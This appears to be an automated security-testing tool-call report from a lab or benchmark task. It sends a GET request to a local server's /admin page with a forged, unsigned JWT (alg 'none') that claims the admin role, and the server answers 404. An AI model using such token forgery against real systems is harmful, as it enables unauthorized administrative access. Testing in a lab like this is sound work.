# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-2-2
- **Identifier**: probe_admin_secret_dashboard
- **Call ID**: 3JUUhRGmXpEMDjNGmPidGjSzZoH

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
headers: 'Cookie: token=eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJ1c2VybmFtZSI6InVzZXIiLCJyb2xlIjoiYWRtaW4ifQ.'
https: auto
method: GET
redirect-times: 0
show-request: "no"
timeout: 10
url: http://127.0.0.1:5003/admin
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (GET http://127.0.0.1:5003/admin)
[info] request packet (273 bytes):
GET /admin HTTP/1.1
Host: 127.0.0.1:5003
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Cookie: token=eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJ1c2VybmFtZSI6InVzZXIiLCJyb2xlIjoiYWRtaW4ifQ.


[info] remote 127.0.0.1:5003 is open
[info] dns: 119ns, connect: 167.891µs, server: 3.254709ms, total: 14.410113ms
[info] response: HTTP/1.1 404 NOT FOUND (body size: 207)
[info] response packet [size:388] saved to /home/djx/yakit-projects/temp/http-response-2828094188.txt
[info] response packet (388 bytes):
HTTP/1.1 404 NOT FOUND
Server: Werkzeug/3.0.3 Python/3.8.17
Date: Fri, 04 Dec 2026 07:07:38 GMT
Content-Type: text/html; charset=utf-8
Connection: close
Content-Length: 207

<!doctype html>
<html lang=en>
<title>404 Not Found</title>
<h1>Not Found</h1>
<p>The requested URL was not found on the server. If you entered the URL manually please check your spelling and try again.</p>

``````````

## STDERR

(empty)
